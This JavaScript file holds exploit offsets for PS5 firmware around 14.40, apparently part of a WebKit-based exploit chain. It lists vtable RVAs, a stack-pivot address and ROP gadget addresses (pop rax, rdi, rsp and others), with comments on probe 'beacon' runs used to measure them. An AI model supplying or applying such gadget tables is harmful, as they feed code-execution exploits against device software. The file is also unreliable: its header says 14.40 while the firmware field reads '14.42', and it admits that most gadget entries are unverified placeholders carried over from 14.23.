// PS5 firmware 14.40 probe offsets — PARTIALLY MEASURED.
// Beacon-derived (runs rid rmxyum7wv/rmxyup8bb, 2026-12-22):
//   wk_client_ap + wk_fake_client_vtable are measured true 14.40 RVAs.
//   The wk_* gadget entries below are still unverified 14.23 placeholders —
//   they are only consumed after the GOT/pivot stages. calibrated:false
//   marks the file as not fully mapped.
const OFFSETS = {
  firmware: '14.42',
  calibrated: false,

  // ── 14.40 measured values ──
  // Module base derived page-true: 0x8_1033C000 (16 KiB aligned, passes
  // is_module_base). Anchor FontFace vtable RVA 0x71a0de8 (+0x4F8 vs 14.23),
  // wrapper +0x40, Set-client +0x40 — consistent with the tiny 232 KB PUP delta.
  wk_client_ap: 0x726dbd0,
  wk_fake_client_vtable: 0x726d948,
  // 14.40 measured (CLIENT-SLOT4 rid rmxyv7s90): the shared empty
  // fontPropertyChanged stub sits at RVA 0x4009C20 (14.23 had 0x4021750,
  // drift -0x17B30). Also equals the CallableWrapper vtable slot 0 (v0 of
  // ROUNDTRIP_GATE), matching upstream claim #478.
  wk_client_font_property_changed: 0x4009c20,
  wk_function_ap: 0x7162570,
  // 14.40 measured (ROUNDTRIP_GATE rid rmxyuru0d): slot2 target RVA 0x47F7D70
  // (14.23 had 0x4800E00 — thunk region drifted -0x9090). Pending byte-level
  // verification via the THUNK_HEX probe beacon before pivot use.
  wk_function_slot2: 0x47f7d70,
  wk_pivot: 0x6ad821e,
  wk_capture: 0x6ad81fb,
  wk_ret: 0x4021750,
  wk_pop_rax_ret: 0x405c71e,
  wk_pop_rdi_ret: 0x40488b2,
  wk_pop_rsi_ret: 0x403ee7a,
  wk_pop_rdx_ret: 0x42b420c,
  wk_pop_rcx_ret: 0x40a0537,
  wk_pop_r8_ret: 0x40ace1c,
  wk_pop_r9_ret: 0x40a0536,
  wk_store_rax_ret: 0x40585af,
  wk_pop_rsp_ret: 0x40c1488,
};
